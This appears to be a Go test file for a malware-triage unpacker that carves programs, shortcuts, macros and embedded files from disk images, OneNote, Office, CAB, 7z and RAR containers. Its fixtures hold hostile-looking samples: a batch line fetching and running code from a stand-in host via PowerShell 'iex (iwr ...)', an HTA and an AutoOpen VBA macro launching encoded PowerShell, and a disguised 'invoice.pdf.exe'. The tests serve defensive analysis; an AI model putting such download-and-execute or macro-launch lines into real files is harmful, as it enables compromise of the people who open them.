package unpack

import (
	"bytes"
	"compress/flate"
	"encoding/binary"
	"hash/crc32"
	"os"
	"strings"
	"testing"
	"unicode/utf16"
)

// minimalPE builds a PE header with one section whose raw data ends at size.
func minimalPE(size int) []byte {
	b := make([]byte, size)
	copy(b, "MZ")
	binary.LittleEndian.PutUint32(b[0x3C:], 0x80)
	copy(b[0x80:], "PE\x00\x00")
	coff := 0x84
	binary.LittleEndian.PutUint16(b[coff:], 0x8664)
	binary.LittleEndian.PutUint16(b[coff+2:], 1)    // sections
	binary.LittleEndian.PutUint16(b[coff+16:], 240) // optional header size (PE32+)
	opt := coff + 20
	binary.LittleEndian.PutUint16(b[opt:], 0x20b)
	sh := opt + 240
	copy(b[sh:], ".text")
	binary.LittleEndian.PutUint32(b[sh+16:], uint32(size-0x200)) // SizeOfRawData
	binary.LittleEndian.PutUint32(b[sh+20:], 0x200)              // PointerToRawData
	for i := 0x200; i < size; i++ {
		b[i] = byte(i*31 + 7)
	}
	return b
}

func minimalLNK() []byte {
	b := make([]byte, 0x4C)
	binary.LittleEndian.PutUint32(b, 0x4C)
	copy(b[4:], lnkCLSID)
	return b
}

func TestPESize(t *testing.T) {
	if n := peSize(minimalPE(0x1200)); n != 0x1200 {
		t.Fatalf("peSize %#x, want 0x1200", n)
	}
	if n := peSize(fakeExe); n != 0 {
		t.Fatalf("not a PE: %d", n)
	}
}

// A VHD with a program, a shortcut and a batch file at sector boundaries,
// as a small FAT or NTFS volume stores them.
func TestCarveVHD(t *testing.T) {
	img := make([]byte, 256<<10)
	pe := minimalPE(0x1400)
	copy(img[0x4000:], pe)
	copy(img[0x8000:], minimalLNK())
	copy(img[0xA000:], "@echo off\r\nstart /b powershell -nop -w hidden -c \"iex (iwr http://x/a)\"\r\n")
	copy(img[0xB000:], "just a readme with nothing that runs in it, long enough to be text")
	copy(img[len(img)-512:], "conectix")
	if k := Kind(img); k != "vhd" {
		t.Fatalf("kind %q", k)
	}
	r := Open(img, DefaultLimits)
	got := paths(r)
	for _, want := range []string{"carved-0x4000.exe", "carved-0x8000.lnk", "carved-0xa000.txt"} {
		if got[want] != "vhd" {
			t.Errorf("missing %s in %v (notes %v)", want, got, r.Notes)
		}
	}
	if _, ok := got["carved-0xb000.txt"]; ok {
		t.Error("a plain text file was carved")
	}
	for _, it := range r.Items {
		if it.Path == "carved-0x4000.exe" && !bytes.Equal(it.Data, pe) {
			t.Errorf("program carved with %d bytes, want %d", len(it.Data), len(pe))
		}
	}
}

func TestDiskKinds(t *testing.T) {
	vhdx := append([]byte("vhdxfile"), make([]byte, 4096)...)
	udf := make([]byte, 0x9100)
	copy(udf[0x8001:], "BEA01")
	copy(udf[0x8801:], "NSR02")
	fat := make([]byte, 64<<10)
	fat[0], fat[510], fat[511] = 0xEB, 0x55, 0xAA
	copy(fat[0x52:], "FAT32   ")
	iso := make([]byte, 0x9100)
	copy(iso[0x8001:], "CD001")
	for name, c := range map[string]struct {
		b    []byte
		want string
	}{"vhdx": {vhdx, "vhdx"}, "udf": {udf, "udf"}, "fat": {fat, "img"}, "iso9660": {iso, "iso"},
		"pe": {minimalPE(64 << 10), ""}} {
		if k := Kind(c.b); k != c.want {
			t.Errorf("%s: kind %q, want %q", name, k, c.want)
		}
	}
}

func TestOneNoteEmbeddedFiles(t *testing.T) {
	var b []byte
	b = append(b, oneMagic...)
	b = append(b, make([]byte, 100)...)
	embed := func(data []byte) {
		b = append(b, oneFileHeader...)
		var n [8]byte
		binary.LittleEndian.PutUint64(n[:], uint64(len(data)))
		b = append(b, n[:]...)
		b = append(b, make([]byte, 12)...)
		b = append(b, data...)
		b = append(b, make([]byte, 16)...) // footer
	}
	hta := []byte("<html><script>new ActiveXObject('WScript.Shell').Run('powershell -enc AAAA')</script></html>")
	embed(hta)
	embed(minimalPE(0x400))
	r := Open(b, DefaultLimits)
	got := paths(r)
	if got["onenote-embedded-1.hta"] != "onenote" || got["onenote-embedded-2.exe"] != "onenote" {
		t.Fatalf("items %v notes %v", got, r.Notes)
	}
}

// The decompression example of [MS-OVBA] 3.2.3.
func TestOVBADecompressSpecExample(t *testing.T) {
	in := []byte{0x01, 0x2F, 0xB0, 0x00, 0x23, 0x61, 0x61, 0x61, 0x62, 0x63, 0x64, 0x65, 0x82, 0x66, 0x00, 0x70,
		0x61, 0x67, 0x68, 0x69, 0x6A, 0x01, 0x38, 0x08, 0x61, 0x6B, 0x6C, 0x00, 0x30, 0x6D, 0x6E, 0x6F, 0x70,
		0x06, 0x71, 0x02, 0x70, 0x04, 0x10, 0x72, 0x73, 0x74, 0x75, 0x76, 0x10, 0x77, 0x78, 0x79, 0x7A, 0x00, 0x3C}
	want := "#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa"
	got, ok := ovbaDecompress(in, 1<<20)
	if !ok || string(got) != want {
		t.Fatalf("got %q, want %q", got, want)
	}
}

// ovbaLiterals compresses b as literal tokens only (valid [MS-OVBA] input).
func ovbaLiterals(b []byte) []byte {
	out := []byte{0x01}
	for len(b) > 0 {
		n := min(len(b), 4096)
		var body []byte
		for i := 0; i < n; i += 8 {
			body = append(body, 0x00)
			body = append(body, b[i:min(i+8, n)]...)
		}
		hdr := uint16(len(body)+2-3) | 0x3<<12 | 0x8000
		out = binary.LittleEndian.AppendUint16(out, hdr)
		out = append(out, body...)
		b = b[n:]
	}
	return out
}

// cfbBuilder writes a version 3 compound file: every stream in regular
// sectors (mini stream cutoff 0), or with mini set, streams under 4096 bytes
// in the mini stream as Office writes them.
type cfbBuilder struct {
	mini    bool
	streams []struct {
		path string
		data []byte
	}
}

func (c *cfbBuilder) add(path string, data []byte) {
	c.streams = append(c.streams, struct {
		path string
		data []byte
	}{path, data})
}

func (c *cfbBuilder) bytes() []byte {
	type node struct {
		name     string
		typ      byte
		children []int
		data     []byte
		start    uint32
	}
	nodes := []*node{{name: "Root Entry", typ: 5}}
	find := func(parent int, name string, typ byte) int {
		for _, ch := range nodes[parent].children {
			if nodes[ch].name == name {
				return ch
			}
		}
		nodes = append(nodes, &node{name: name, typ: typ})
		nodes[parent].children = append(nodes[parent].children, len(nodes)-1)
		return len(nodes) - 1
	}
	for _, s := range c.streams {
		parts := strings.Split(s.path, "/")
		cur := 0
		for i, p := range parts {
			if i == len(parts)-1 {
				n := find(cur, p, 2)
				nodes[n].data = s.data
			} else {
				cur = find(cur, p, 1)
			}
		}
	}
	var sectors [][]byte
	var fat []uint32
	chain := func(data []byte) uint32 {
		if len(data) == 0 {
			return cfbEndOfChain
		}
		first := uint32(len(sectors))
		for off := 0; off < len(data); off += 512 {
			sec := make([]byte, 512)
			copy(sec, data[off:min(off+512, len(data))])
			sectors = append(sectors, sec)
			fat = append(fat, uint32(len(sectors)))
		}
		fat[len(fat)-1] = cfbEndOfChain
		return first
	}
	var miniStream []byte
	var miniFAT []uint32
	for _, n := range nodes {
		if n.typ != 2 {
			continue
		}
		if c.mini && len(n.data) < 4096 && len(n.data) > 0 {
			n.start = uint32(len(miniStream) / 64)
			for off := 0; off < len(n.data); off += 64 {
				sec := make([]byte, 64)
				copy(sec, n.data[off:min(off+64, len(n.data))])
				miniStream = append(miniStream, sec...)
				miniFAT = append(miniFAT, uint32(len(miniStream)/64))
			}
			miniFAT[len(miniFAT)-1] = cfbEndOfChain
			continue
		}
		n.start = chain(n.data)
	}
	rootStart, miniFATStart := uint32(cfbEndOfChain), uint32(cfbEndOfChain)
	if len(miniStream) > 0 {
		rootStart = chain(miniStream)
		mf := make([]byte, 0, 4*len(miniFAT))
		for _, v := range miniFAT {
			mf = binary.LittleEndian.AppendUint32(mf, v)
		}
		for len(mf)%512 != 0 {
			mf = binary.LittleEndian.AppendUint32(mf, cfbFree)
		}
		miniFATStart = chain(mf)
	}
	dir := make([]byte, 128*len(nodes))
	for i, n := range nodes {
		e := dir[128*i:]
		u := utf16.Encode([]rune(n.name))
		for j, v := range u {
			binary.LittleEndian.PutUint16(e[2*j:], v)
		}
		binary.LittleEndian.PutUint16(e[0x40:], uint16(2*len(u)+2))
		e[0x42] = n.typ
		binary.LittleEndian.PutUint32(e[0x44:], cfbNoStream)
		binary.LittleEndian.PutUint32(e[0x48:], cfbNoStream)
		binary.LittleEndian.PutUint32(e[0x4C:], cfbNoStream)
		binary.LittleEndian.PutUint32(e[0x74:], n.start)
		binary.LittleEndian.PutUint64(e[0x78:], uint64(len(n.data)))
		if n.typ == 5 {
			binary.LittleEndian.PutUint32(e[0x74:], rootStart)
			binary.LittleEndian.PutUint64(e[0x78:], uint64(len(miniStream)))
		}
	}
	// children as a right-leaning chain of siblings
	for i, n := range nodes {
		if len(n.children) > 0 {
			binary.LittleEndian.PutUint32(dir[128*i+0x4C:], uint32(n.children[0]))
			for k := 0; k+1 < len(n.children); k++ {
				binary.LittleEndian.PutUint32(dir[128*n.children[k]+0x48:], uint32(n.children[k+1]))
			}
		}
	}
	dirStart := chain(dir)
	fatSector := uint32(len(sectors))
	fat = append(fat, 0xFFFFFFFD) // the FAT's own sector
	sectors = append(sectors, make([]byte, 512))
	for i, v := range fat {
		binary.LittleEndian.PutUint32(sectors[fatSector][4*i:], v)
	}
	for i := len(fat); i < 128; i++ {
		binary.LittleEndian.PutUint32(sectors[fatSector][4*i:], cfbFree)
	}
	hdr := make([]byte, 512)
	copy(hdr, cfbMagic)
	binary.LittleEndian.PutUint16(hdr[0x18:], 0x3E)
	binary.LittleEndian.PutUint16(hdr[0x1A:], 3)
	binary.LittleEndian.PutUint16(hdr[0x1C:], 0xFFFE)
	binary.LittleEndian.PutUint16(hdr[0x1E:], 9)
	binary.LittleEndian.PutUint16(hdr[0x20:], 6)
	binary.LittleEndian.PutUint32(hdr[0x2C:], 1)
	binary.LittleEndian.PutUint32(hdr[0x30:], dirStart)
	if c.mini {
		binary.LittleEndian.PutUint32(hdr[0x38:], 4096)
	} // else cutoff 0: no mini stream
	binary.LittleEndian.PutUint32(hdr[0x3C:], miniFATStart)
	binary.LittleEndian.PutUint32(hdr[0x44:], cfbEndOfChain)
	binary.LittleEndian.PutUint32(hdr[0x4C:], fatSector)
	for i := 1; i < 109; i++ {
		binary.LittleEndian.PutUint32(hdr[0x4C+4*i:], cfbFree)
	}
	out := hdr
	for _, s := range sectors {
		out = append(out, s...)
	}
	return out
}

func dirRecord(id uint16, data []byte) []byte {
	b := binary.LittleEndian.AppendUint16(nil, id)
	b = binary.LittleEndian.AppendUint32(b, uint32(len(data)))
	return append(b, data...)
}

// A Word document's macro project: the dir stream names module "NewMacros"
// whose source starts after 16 bytes of p-code; an embedded package and an
// MSI-style program stream ride along.
func TestCFBMacrosPackagesAndPrograms(t *testing.T) {
	src := []byte("Attribute VB_Name = \"NewMacros\"\r\nSub AutoOpen()\r\n  Shell \"powershell -enc AAAA\"\r\nEnd Sub\r\n")
	var dir []byte
	dir = append(dir, dirRecord(0x0001, []byte{1, 0, 0, 0})...) // PROJECTSYSKIND
	dir = append(dir, 0x09, 0x00, 4, 0, 0, 0, 1, 2, 3, 4, 5, 6) // PROJECTVERSION: 6 bytes after a size of 4
	dir = append(dir, dirRecord(0x0019, []byte("NewMacros"))...)
	dir = append(dir, dirRecord(0x001A, []byte("NewMacros"))...)
	dir = append(dir, dirRecord(0x0031, []byte{16, 0, 0, 0})...)
	dir = append(dir, dirRecord(0x002B, nil)...)
	module := append(bytes.Repeat([]byte{0xAA}, 16), ovbaLiterals(src)...)

	pkg := []byte{0, 0, 0, 0, 2, 0}
	pkg = append(pkg, "invoice.pdf.exe\x00C:\\x\\invoice.pdf.exe\x00"...)
	pkg = append(pkg, 0, 0, 3, 0)
	tmp := "C:\\tmp\\invoice.pdf.exe\x00"
	pkg = binary.LittleEndian.AppendUint32(pkg, uint32(len(tmp)))
	pkg = append(pkg, tmp...)
	body := minimalPE(0x600)
	pkg = binary.LittleEndian.AppendUint32(pkg, uint32(len(body)))
	pkg = append(pkg, body...)

	for _, mini := range []bool{false, true} {
		c := cfbBuilder{mini: mini}
		c.add("Macros/VBA/dir", ovbaLiterals(dir))
		c.add("Macros/VBA/NewMacros", module)
		c.add("Macros/VBA/_VBA_PROJECT", []byte{0xCC, 0x61, 0xFF, 0xFF})
		c.add("ObjectPool/_1/\x01Ole10Native", pkg)
		c.add("Binary.CustomAction", minimalPE(0x800))
		c.add("WordDocument", bytes.Repeat([]byte{0xEC, 0xA5, 0xC1, 0x00}, 300))
		checkMacroDoc(t, c.bytes(), src, body)
	}
}

func checkMacroDoc(t *testing.T, doc, src, body []byte) {
	t.Helper()
	if Kind(doc) != "ole" {
		t.Fatalf("kind %q", Kind(doc))
	}
	r := Open(doc, DefaultLimits)
	got := paths(r)
	if got["vba/NewMacros.bas"] != "vba" || got["invoice.pdf.exe"] != "ole_package" || got["Binary.CustomAction"] != "ole" {
		t.Fatalf("items %v notes %v", got, r.Notes)
	}
	if _, ok := got["WordDocument"]; ok {
		t.Error("document text stream was returned")
	}
	for _, it := range r.Items {
		if it.Path == "vba/NewMacros.bas" && !bytes.Equal(it.Data, src) {
			t.Errorf("macro source %q", it.Data)
		}
		if it.Path == "invoice.pdf.exe" && !bytes.Equal(it.Data, body) {
			t.Error("package content differs")
		}
	}
}

// A .docm: the zip holds vbaProject.bin, whose macros come out two levels down.
func TestDocmMacros(t *testing.T) {
	src := []byte("Attribute VB_Name = \"Module1\"\r\nSub Document_Open()\r\nEnd Sub\r\n")
	var dir []byte
	dir = append(dir, dirRecord(0x001A, []byte("Module1"))...)
	dir = append(dir, dirRecord(0x0031, []byte{0, 0, 0, 0})...)
	dir = append(dir, dirRecord(0x002B, nil)...)
	var c cfbBuilder
	c.add("VBA/dir", ovbaLiterals(dir))
	c.add("VBA/Module1", ovbaLiterals(src))
	docm := zipOf(t, map[string][]byte{"word/vbaProject.bin": c.bytes(), "word/document.xml": []byte("<w:document/>")})
	r := Open(docm, DefaultLimits)
	if got := paths(r); got["word/vbaProject.bin|vba/Module1.bas"] != "vba" {
		t.Fatalf("items %v notes %v", got, r.Notes)
	}
}

func cabOf(t *testing.T, mszip bool, files map[string][]byte, order []string) []byte {
	t.Helper()
	var folder []byte
	type ent struct {
		name     string
		off, len int
	}
	var ents []ent
	for _, n := range order {
		ents = append(ents, ent{n, len(folder), len(files[n])})
		folder = append(folder, files[n]...)
	}
	var blocks [][]byte
	var ucbs []int
	for off := 0; off < len(folder); off += 32768 {
		chunk := folder[off:min(off+32768, len(folder))]
		ucbs = append(ucbs, len(chunk))
		if !mszip {
			blocks = append(blocks, chunk)
			continue
		}
		var buf bytes.Buffer
		buf.WriteString("CK")
		w, _ := flate.NewWriterDict(&buf, flate.BestCompression, folder[max(0, off-32768):off])
		w.Write(chunk)
		w.Close()
		blocks = append(blocks, buf.Bytes())
	}
	hdrLen, folderLen := 36, 8
	filesLen := 0
	for _, e := range ents {
		filesLen += 16 + len(e.name) + 1
	}
	dataOff := hdrLen + folderLen + filesLen
	var b []byte
	b = append(b, "MSCF"...)
	b = binary.LittleEndian.AppendUint32(b, 0)
	b = binary.LittleEndian.AppendUint32(b, 0) // cbCabinet (not checked)
	b = binary.LittleEndian.AppendUint32(b, 0)
	b = binary.LittleEndian.AppendUint32(b, uint32(hdrLen+folderLen))
	b = binary.LittleEndian.AppendUint32(b, 0)
	b = append(b, 3, 1)
	b = binary.LittleEndian.AppendUint16(b, 1)
	b = binary.LittleEndian.AppendUint16(b, uint16(len(ents)))
	b = binary.LittleEndian.AppendUint16(b, 0)
	b = binary.LittleEndian.AppendUint16(b, 0)
	b = binary.LittleEndian.AppendUint16(b, 0)
	b = binary.LittleEndian.AppendUint32(b, uint32(dataOff))
	b = binary.LittleEndian.AppendUint16(b, uint16(len(blocks)))
	comp := uint16(0)
	if mszip {
		comp = 1
	}
	b = binary.LittleEndian.AppendUint16(b, comp)
	for _, e := range ents {
		b = binary.LittleEndian.AppendUint32(b, uint32(e.len))
		b = binary.LittleEndian.AppendUint32(b, uint32(e.off))
		b = binary.LittleEndian.AppendUint16(b, 0)
		b = append(b, 0, 0, 0, 0, 0x20, 0)
		b = append(b, e.name...)
		b = append(b, 0)
	}
	for i, blk := range blocks {
		b = binary.LittleEndian.AppendUint32(b, 0)
		b = binary.LittleEndian.AppendUint16(b, uint16(len(blk)))
		b = binary.LittleEndian.AppendUint16(b, uint16(ucbs[i]))
		b = append(b, blk...)
	}
	return b
}

func TestCabStoredAndMSZIP(t *testing.T) {
	big := bytes.Repeat([]byte("abcdefghij0123456789"), 5000) // 100 KB: several MSZIP blocks
	files := map[string][]byte{"setup.exe": minimalPE(0x800), "big.dat": big, "run.vbs": []byte("CreateObject(\"WScript.Shell\")")}
	order := []string{"setup.exe", "big.dat", "run.vbs"}
	for _, mszip := range []bool{false, true} {
		r := Open(cabOf(t, mszip, files, order), DefaultLimits)
		got := map[string][]byte{}
		for _, it := range r.Items {
			got[it.Path] = it.Data
		}
		for name, want := range files {
			if !bytes.Equal(got[name], want) {
				t.Fatalf("mszip=%v: %s: %d bytes, want %d (notes %v)", mszip, name, len(got[name]), len(want), r.Notes)
			}
		}
	}
}

func TestSevenZip(t *testing.T) {
	b, err := os.ReadFile("testdata/small.7z") // bsdtar --format=7zip, LZMA2: docs/invoice.bat, docs/payload.exe
	if err != nil {
		t.Fatal(err)
	}
	r := Open(b, DefaultLimits)
	got := map[string]string{}
	for _, it := range r.Items {
		got[it.Path] = string(it.Data)
	}
	if !strings.Contains(got["docs/invoice.bat"], "powershell -nop -w hidden") || !strings.HasPrefix(got["docs/payload.exe"], "MZ fake") {
		t.Fatalf("items %v notes %v", paths(r), r.Notes)
	}
}

// rar4Stored builds a RAR 1.5-4.x archive with stored (uncompressed) files.
func rar4Stored(files map[string][]byte, order []string) []byte {
	b := []byte("Rar!\x1a\x07\x00")
	block := func(typ byte, flags uint16, rest []byte) []byte {
		h := []byte{typ}
		h = binary.LittleEndian.AppendUint16(h, flags)
		h = binary.LittleEndian.AppendUint16(h, uint16(2+len(h)+2+len(rest)))
		h = append(h, rest...)
		crc := uint16(crc32.ChecksumIEEE(h))
		return append(binary.LittleEndian.AppendUint16(nil, crc), h...)
	}
	b = append(b, block(0x73, 0, make([]byte, 6))...)
	for _, name := range order {
		data := files[name]
		var r []byte
		r = binary.LittleEndian.AppendUint32(r, uint32(len(data))) // packed
		r = binary.LittleEndian.AppendUint32(r, uint32(len(data))) // unpacked
		r = append(r, 2)                                           // host OS: Windows
		r = binary.LittleEndian.AppendUint32(r, crc32.ChecksumIEEE(data))
		r = binary.LittleEndian.AppendUint32(r, 0x5A210000) // DOS time
		r = append(r, 20, 0x30)                             // version 2.0, method store
		r = binary.LittleEndian.AppendUint16(r, uint16(len(name)))
		r = binary.LittleEndian.AppendUint32(r, 0x20)
		r = append(r, name...)
		b = append(b, block(0x74, 0x8000, r)...)
		b = append(b, data...)
	}
	return b
}

func TestRAR(t *testing.T) {
	files := map[string][]byte{"invoice.exe": minimalPE(0x600), "readme.txt": []byte("open invoice.exe")}
	r := Open(rar4Stored(files, []string{"invoice.exe", "readme.txt"}), DefaultLimits)
	got := map[string][]byte{}
	for _, it := range r.Items {
		got[it.Path] = it.Data
	}
	for name, want := range files {
		if !bytes.Equal(got[name], want) {
			t.Fatalf("%s: %d bytes (notes %v, items %v)", name, len(got[name]), r.Notes, paths(r))
		}
	}
}

// Garbage behind every new magic must not panic or loop.
func TestNewFormatsSurviveGarbage(t *testing.T) {
	seeds := [][]byte{cfbMagic, oneMagic, []byte("MSCF\x00\x00\x00\x00"), []byte("7z\xbc\xaf\x27\x1c"),
		[]byte("Rar!\x1a\x07\x00"), []byte("vhdxfile"), []byte("conectix")}
	for _, s := range seeds {
		for _, n := range []int{len(s), 600, 5000, 70000} {
			b := make([]byte, n)
			copy(b, s)
			for i := len(s); i < n; i++ {
				b[i] = byte(i * 2654435761 >> 13)
			}
			Open(b, DefaultLimits)
		}
	}
}
